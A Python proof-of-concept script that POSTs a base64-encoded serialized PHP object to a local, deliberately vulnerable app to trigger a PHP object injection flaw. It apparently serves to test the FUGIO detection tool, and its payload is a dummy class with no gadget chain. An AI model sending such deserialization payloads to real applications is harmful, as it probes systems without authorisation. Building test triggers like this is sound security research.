#!/usr/bin/env python3
# Vulnerable App - PoC to trigger POI vulnerability for FUGIO testing

import requests
import sys
import base64

def printUsageAndExit():
    print("[#] Usage: python trigger_poc.py [BASEURL]")
    print("[#] Examples:")
    print("[#]   python trigger_poc.py http://localhost:8000/index.php")
    print("[#]   python trigger_poc.py http://localhost:7272/vulnerable_app/index.php")
    print("[#]   python trigger_poc.py http://localhost/vulnerable_app/index.php")
    print("[#]")
    print("[#] Note: Make sure the URL matches where your app is actually running!")
    exit()

if __name__ != '__main__':
    exit()

if len(sys.argv) < 2:
    printUsageAndExit()

BASEURL = sys.argv[1]

# FUGIO trigger payload
TRIGGER_INPUT = 'O:17:"dummy_class_r353t":1:{s:12:"used_methods";a:0:{}}'

print("[#] Triggering POI vulnerability...")
print("[#] Base URL: {}".format(BASEURL))
print("[#] Endpoint: {} (POST)".format(BASEURL))
print("[#] Parameter: data")
print("[#] Payload (raw): {}".format(TRIGGER_INPUT))

# Send POST request with base64 encoded payload (as FUGIO does)
payload_b64 = base64.b64encode(TRIGGER_INPUT.encode("ascii")).decode("ascii")
print("[#] Payload (base64): {}".format(payload_b64))

data = {
    "data": payload_b64
}

try:
    print("\n[#] Sending POST request...")
    response = requests.post(BASEURL, data=data, timeout=10)
    print("[+] Request sent successfully")
    print("[+] Status code: {}".format(response.status_code))
    
    if response.status_code == 500:
        print("[!] ❌ Server Error (500)")
        print("[!] This usually means PHP error. Check Apache error log:")
        print("[!]   sudo tail -20 /var/log/apache2/error.log")
        print("\n[!] Full response:")
        print(response.text[:500])
    elif "Unserialize successful" in response.text:
        print("[+] ✅ POI vulnerability triggered!")
        print("[+] FUGIO should detect this in the terminal running ./run.py")
    elif "Processing input" in response.text:
        print("[+] ✅ Request received by app")
        print("[!] Check if FUGIO detected the POI")
    else:
        print("[!] Response doesn't show expected message")
        print("[!] Status code: {}".format(response.status_code))
        print("[!] Response preview: {}".format(response.text[:500]))
        
except requests.exceptions.ConnectionError:
    print("[!] Error: Cannot connect to {}".format(BASEURL))
    print("[!] Make sure the web server is running")
except Exception as e:
    print("[!] Error: {}".format(str(e)))

